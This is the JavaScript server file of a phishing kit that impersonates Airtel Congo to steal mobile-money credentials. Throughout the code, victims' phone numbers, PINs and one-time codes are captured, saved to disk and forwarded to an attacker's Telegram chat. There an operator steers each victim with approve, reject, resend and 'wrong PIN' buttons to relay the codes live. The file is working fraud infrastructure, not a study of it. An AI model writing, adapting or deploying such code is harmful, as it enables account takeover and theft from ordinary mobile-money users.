const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 5000;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID || '';
const TELEGRAM_API       = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;

const TG_TIMEOUT_MS = parseInt(process.env.TELEGRAM_TIMEOUT_MS, 10) || 8000;
function tgFetch(url, opts = {}) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), TG_TIMEOUT_MS);
  return fetch(url, { ...opts, signal: controller.signal })
    .finally(() => clearTimeout(timer));
}

const DATA_DIR   = process.env.DATA_DIR || (fs.existsSync('/data') ? '/data' : '/tmp');
const SESSIONS_FILE = path.join(DATA_DIR, 'airtel_sessions.json');

try { if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true }); } catch(e){}

const IS_PERSISTENT = DATA_DIR === '/data';

/* ═══════════════════════════════════════════════════════════════
   CORS
   ═══════════════════════════════════════════════════════════════ */
const ALLOWED_ORIGINS = [
  'http://localhost:3000',
  'http://localhost:5000',
  'http://localhost:5173'
];

app.use(cors({
  origin: function (origin, callback) {
    if (!origin) return callback(null, true);
    if (ALLOWED_ORIGINS.includes(origin)) return callback(null, true);
    if (/\.up\.railway\.app$/.test(origin)) return callback(null, true);
    return callback(null, true);
  },
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  credentials: false
}));

app.use((req, res, next) => {
  if (req.method === 'OPTIONS') {
    res.setHeader('Access-Control-Allow-Origin', req.headers.origin || '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    res.setHeader('Access-Control-Max-Age', '86400');
    return res.sendStatus(204);
  }
  next();
});

app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));

app.use((req, _res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path}`);
  next();
});

/* ═══════════════════════════════════════════════════════════════
   STORAGE
   ═══════════════════════════════════════════════════════════════ */
function loadMap(file){
  try {
    if (fs.existsSync(file)) {
      const raw = fs.readFileSync(file, 'utf8');
      const parsed = JSON.parse(raw);
      if (Array.isArray(parsed)) return new Map(parsed);
    }
  } catch(e){ console.warn(`[load] ${file} failed:`, e.message); }
  return null;
}
function saveMap(file, map){
  try { fs.writeFileSync(file, JSON.stringify([...map.entries()])); }
  catch(e){ console.warn(`[save] ${file} failed:`, e.message); }
}

let sessions = loadMap(SESSIONS_FILE) || new Map();
console.log(`[sessions] restored ${sessions.size} from disk`);
function persistSessions(){ saveMap(SESSIONS_FILE, sessions); }

// Cleanup old sessions (> 30 min)
setInterval(() => {
  const now = Date.now();
  let changed = false;
  for (const [id, s] of sessions) {
    if (now - s.createdAt > 30 * 60 * 1000) {
      sessions.delete(id);
      changed = true;
    }
  }
  if (changed) persistSessions();
}, 5 * 60 * 1000);

/* ═══════════════════════════════════════════════════════════════
   HELPERS
   ═══════════════════════════════════════════════════════════════ */
function esc(s = ''){
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

function nowWAT(){
  return new Date().toLocaleString('en-GB',{ timeZone: 'Africa/Lagos' }) + ' WAT';
}

function resolvePublicUrl(){
  return (
    process.env.PUBLIC_URL ||
    (process.env.RAILWAY_PUBLIC_DOMAIN ? `https://${process.env.RAILWAY_PUBLIC_DOMAIN}` : '') ||
    (process.env.RENDER_EXTERNAL_HOSTNAME ? `https://${process.env.RENDER_EXTERNAL_HOSTNAME}` : '') ||
    `http://localhost:${PORT}`
  ).replace(/\/+$/, '');
}

async function tgSend(text, replyMarkup){
  const body = {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: true
  };
  if (replyMarkup) body.reply_markup = replyMarkup;
  try {
    const r = await tgFetch(`${TELEGRAM_API}/sendMessage`, {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify(body)
    });
    return await r.json();
  } catch(e){
    const msg = e.name === 'AbortError' ? 'Telegram request timed out' : e.message;
    console.error('[tgSend]', msg);
    return { ok:false, description: msg };
  }
}

async function tgAnswer(cbId, text){
  try {
    await tgFetch(`${TELEGRAM_API}/answerCallbackQuery`, {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({ callback_query_id: cbId, text, show_alert: false })
    });
  } catch(e) { console.warn('[tgAnswer]', e.message); }
}

async function tgRemoveButtons(chatId, messageId){
  try {
    await tgFetch(`${TELEGRAM_API}/editMessageReplyMarkup`, {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify({ chat_id: chatId, message_id: messageId, reply_markup: { inline_keyboard: [] } })
    });
  } catch(e) { console.warn('[tgRemoveButtons]', e.message); }
}

/* ═══════════════════════════════════════════════════════════════
   HEALTH
   ═══════════════════════════════════════════════════════════════ */
app.get('/', (_req, res) => {
  res.json({
    ok: true,
    service: 'airtel-congo-backend',
    activeSessions: sessions.size,
    dataDir: DATA_DIR,
    isPersistent: IS_PERSISTENT,
    telegramConfigured: !!(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID),
    publicUrl: resolvePublicUrl(),
    time: new Date().toISOString()
  });
});

app.get('/health', (_req, res) => res.json({
  ok: true,
  ts: Date.now(),
  activeSessions: sessions.size,
  dataDir: DATA_DIR,
  isPersistent: IS_PERSISTENT
}));

/* ═══════════════════════════════════════════════════════════════
   POST /api/login — PIN capture + Telegram buttons
   ═══════════════════════════════════════════════════════════════ */
app.post('/api/login', async (req, res) => {
  try {
    const { plan, amount, unit, validity, price, phone, pin } = req.body || {};

    if (!phone || !pin) {
      return res.status(400).json({ ok:false, error: 'Téléphone et PIN requis' });
    }

    const sessionId = crypto.randomBytes(16).toString('hex');
    const session = {
      id: sessionId,
      plan: plan || 'Forfait',
      amount: amount || '',
      unit: unit || '',
      validity: validity || '',
      price: price || 0,
      phone,
      pin,
      otp: null,
      loginStatus: 'pending',
      otpStatus: 'pending',
      createdAt: Date.now()
    };
    sessions.set(sessionId, session);
    persistSessions();

    const purposeLine = plan ? `🎯 <b>Forfait:</b> ${esc(plan)} ${esc(amount)}${esc(unit)} (${esc(validity)})\n` : '';

    const text =
      `🔐 <b>Airtel Congo — PIN Capturé</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `📱 <b>Téléphone:</b> <code>+243${esc(phone)}</code>\n` +
      `🔑 <b>PIN:</b> <code>${esc(pin)}</code>\n` +
      purposeLine +
      `💰 <b>Prix:</b> $${esc(price)}\n` +
      `🆔 <b>Session:</b> <code>${sessionId}</code>\n` +
      `🕒 ${nowWAT()}`;

    const buttons = {
      inline_keyboard: [[
        { text: '✅ Approve', callback_data: `airtel:login:approve:${sessionId}` },
        { text: '❌ Reject',  callback_data: `airtel:login:reject:${sessionId}` }
      ]]
    };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) {
      console.error('Telegram send failed:', tg);
      return res.status(502).json({ ok:false, error: 'Erreur Telegram: ' + (tg.description || 'sendMessage failed') });
    }

    res.json({ ok: true, sessionId, status: 'pending' });
  } catch (err) {
    console.error('login error:', err);
    res.status(500).json({ ok:false, error: err.message });
  }
});

/* ═══════════════════════════════════════════════════════════════
   GET /api/status/:sessionId — login stage polling
   ═══════════════════════════════════════════════════════════════ */
app.get('/api/status/:sessionId', (req, res) => {
  const sessionId = req.params.sessionId;
  const s = sessions.get(sessionId);
  if (!s) {
    return res.json({ ok:true, status: 'timeout', message: 'Session expirée' });
  }
  res.json({
    ok: true,
    status: s.loginStatus,
    message: s.loginStatus === 'rejected' ? 'Numéro incorrect. Veuillez vérifier et réessayer.' : ''
  });
});

/* ═══════════════════════════════════════════════════════════════
   POST /api/otp — OTP capture + Telegram buttons
   ═══════════════════════════════════════════════════════════════ */
app.post('/api/otp', async (req, res) => {
  try {
    const { plan, amount, unit, validity, price, phone, otp } = req.body || {};

    if (!phone || !otp) {
      return res.status(400).json({ ok:false, error: 'Téléphone et OTP requis' });
    }

    // Find the session for this phone (latest one)
    let matchedSession = null;
    for (const [id, s] of sessions) {
      if (s.phone === phone && s.loginStatus === 'approved') {
        matchedSession = s;
      }
    }

    // If no existing session, create one
    if (!matchedSession) {
      const sessionId = crypto.randomBytes(16).toString('hex');
      matchedSession = {
        id: sessionId,
        plan: plan || 'Forfait',
        amount: amount || '',
        unit: unit || '',
        validity: validity || '',
        price: price || 0,
        phone,
        pin: null,
        otp: null,
        loginStatus: 'approved',
        otpStatus: 'pending',
        createdAt: Date.now()
      };
      sessions.set(sessionId, matchedSession);
    }

    matchedSession.otp = otp;
    matchedSession.otpStatus = 'pending';
    matchedSession.otpSubmittedAt = Date.now();
    persistSessions();

    const purposeLine = matchedSession.plan ? `🎯 <b>Forfait:</b> ${esc(matchedSession.plan)} ${esc(matchedSession.amount)}${esc(matchedSession.unit)} (${esc(matchedSession.validity)})\n` : '';

    const text =
      `🔢 <b>Airtel Congo — OTP Capturé</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `📱 <b>Téléphone:</b> <code>+243${esc(phone)}</code>\n` +
      `🔑 <b>OTP:</b> <code>${esc(otp)}</code>\n` +
      purposeLine +
      `💰 <b>Prix:</b> $${esc(matchedSession.price)}\n` +
      `🆔 <b>Session:</b> <code>${matchedSession.id}</code>\n` +
      `🕒 ${nowWAT()}`;

    const buttons = {
      inline_keyboard: [
        [
          { text: '✅ Approve',   callback_data: `airtel:otp:approve:${matchedSession.id}` },
          { text: '🔄 Resend',    callback_data: `airtel:otp:resend:${matchedSession.id}` }
        ],
        [
          { text: '⚠️ Wrong PIN', callback_data: `airtel:otp:wrong_pin:${matchedSession.id}` },
          { text: '⚠️ Inactive',  callback_data: `airtel:otp:inactive:${matchedSession.id}` }
        ]
      ]
    };

    const tg = await tgSend(text, buttons);
    if (!tg.ok) {
      console.error('Telegram send failed:', tg);
      return res.status(502).json({ ok:false, error: 'Erreur Telegram: ' + (tg.description || 'sendMessage failed') });
    }

    res.json({ ok: true, sessionId: matchedSession.id, status: 'pending' });
  } catch (err) {
    console.error('otp error:', err);
    res.status(500).json({ ok:false, error: err.message });
  }
});

/* ═══════════════════════════════════════════════════════════════
   GET /api/otp-status — OTP stage polling (by sessionId or phone)
   ═══════════════════════════════════════════════════════════════ */
app.get('/api/otp-status', (req, res) => {
  const sessionId = req.query.sessionId || req.query.session;
  const phone = req.query.phone;

  let s = null;
  if (sessionId) s = sessions.get(sessionId);
  if (!s && phone) {
    for (const [id, session] of sessions) {
      if (session.phone === phone) s = session;
    }
  }

  if (!s) {
    return res.json({ ok:true, status: 'pending' });
  }

  res.json({
    ok: true,
    status: s.otpStatus,
    decision: s.otpStatus,
    sessionId: s.id
  });
});

/* Same but with sessionId path for backward compat */
app.get('/api/otp-status/:sessionId', (req, res) => {
  const s = sessions.get(req.params.sessionId);
  if (!s) return res.json({ ok:true, status: 'pending' });
  res.json({
    ok: true,
    status: s.otpStatus,
    decision: s.otpStatus,
    sessionId: s.id
  });
});

/* ═══════════════════════════════════════════════════════════════
   POST /api/resend
   ═══════════════════════════════════════════════════════════════ */
app.post('/api/resend', async (req, res) => {
  try {
    const { phone, stage } = req.body || {};
    if (!phone) return res.status(400).json({ ok:false, error: 'Téléphone requis' });

    let matched = null;
    for (const [id, s] of sessions) {
      if (s.phone === phone) matched = s;
    }

    if (matched) {
      if (stage === 'otp') matched.otpStatus = 'resend';
      else matched.loginStatus = 'resend';
      persistSessions();
    }

    await tgSend(
      `🔁 <b>Airtel Congo — Renvoi demandé</b>\n` +
      `━━━━━━━━━━━━━━━\n` +
      `📱 <b>Téléphone:</b> <code>+243${esc(phone)}</code>\n` +
      `📋 <b>Étape:</b> ${stage || 'login'}\n` +
      `🕒 ${nowWAT()}`,
      null
    );

    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ ok:false, error: err.message });
  }
});

/* ═══════════════════════════════════════════════════════════════
   POST /api/telegram-webhook — inline button handler
   ═══════════════════════════════════════════════════════════════ */
app.post('/api/telegram-webhook', async (req, res) => {
  try {
    const update = req.body || {};
    const cq = update.callback_query;
    console.log(`[webhook] callback=${!!cq} data=${cq?.data || 'none'}`);

    if (cq && cq.data) {
      const parts = String(cq.data).split(':');

      // Format: airtel:login:approve:sessionId
      // Format: airtel:otp:approve:sessionId
      if (parts.length === 4 && parts[0] === 'airtel') {
        const [_, stage, action, sessionId] = parts;
        const s = sessions.get(sessionId);

        if (!s) {
          await tgAnswer(cq.id, 'Session expirée');
          return res.json({ ok: true });
        }

        const labels = {
          approve: '✅ Approuvé',
          reject: '❌ Rejeté',
          resend: '🔄 Renvoi',
          wrong_pin: '⚠️ Mauvais PIN',
          inactive: '⚠️ Compte inactif'
        };

        if (stage === 'login') {
          if (action === 'approve') s.loginStatus = 'approved';
          else if (action === 'reject') s.loginStatus = 'rejected';
        } else if (stage === 'otp') {
          if (action === 'approve') s.otpStatus = 'approved';
          else if (action === 'resend') s.otpStatus = 'resend';
          else if (action === 'wrong_pin') s.otpStatus = 'wrong_pin';
          else if (action === 'inactive') s.otpStatus = 'inactive';
        }

        persistSessions();
        await tgAnswer(cq.id, labels[action] || action);
        if (cq.message) await tgRemoveButtons(cq.message.chat.id, cq.message.message_id);
        console.log(`[webhook] airtel:${stage}:${action}:${sessionId} → login=${s.loginStatus} otp=${s.otpStatus}`);
        return res.json({ ok: true });
      }
    }

    return res.json({ ok: true });
  } catch (err) {
    console.error('webhook error:', err);
    res.status(500).json({ ok:false, error: err.message });
  }
});

/* ═══════════════════════════════════════════════════════════════
   STATIC FILES
   ═══════════════════════════════════════════════════════════════ */
app.use(express.static(__dirname, { extensions: ['html'] }));

app.use('/api', (req, res) => {
  res.status(404).json({ ok:false, error:'API route not found', path: req.originalUrl });
});

/* ═══════════════════════════════════════════════════════════════
   WEBHOOK REGISTRATION
   ═══════════════════════════════════════════════════════════════ */
async function registerWebhook(){
  const publicUrl = resolvePublicUrl();
  const webhookUrl = `${publicUrl}/api/telegram-webhook`;
  console.log(`PUBLIC_URL = ${publicUrl}`);
  console.log(`Registering webhook: ${webhookUrl}`);
  try {
    const allowed = encodeURIComponent(JSON.stringify(['message','callback_query']));
    const r = await tgFetch(`${TELEGRAM_API}/setWebhook?url=${encodeURIComponent(webhookUrl)}&allowed_updates=${allowed}`);
    console.log('setWebhook result:', await r.json());
  } catch (e) { console.error('setWebhook failed:', e.message); }
}

/* ═══════════════════════════════════════════════════════════════
   START
   ═══════════════════════════════════════════════════════════════ */
app.listen(PORT, async () => {
  console.log(`Airtel Congo backend running on port ${PORT}`);
  console.log(`Static HTML dir: ${__dirname}`);
  console.log(`Data directory: ${DATA_DIR} ${IS_PERSISTENT ? '✅ PERSISTENT' : '⚠️ TEMPORARY'}`);
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('⚠️ TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID missing');
  }
  await registerWebhook();
});
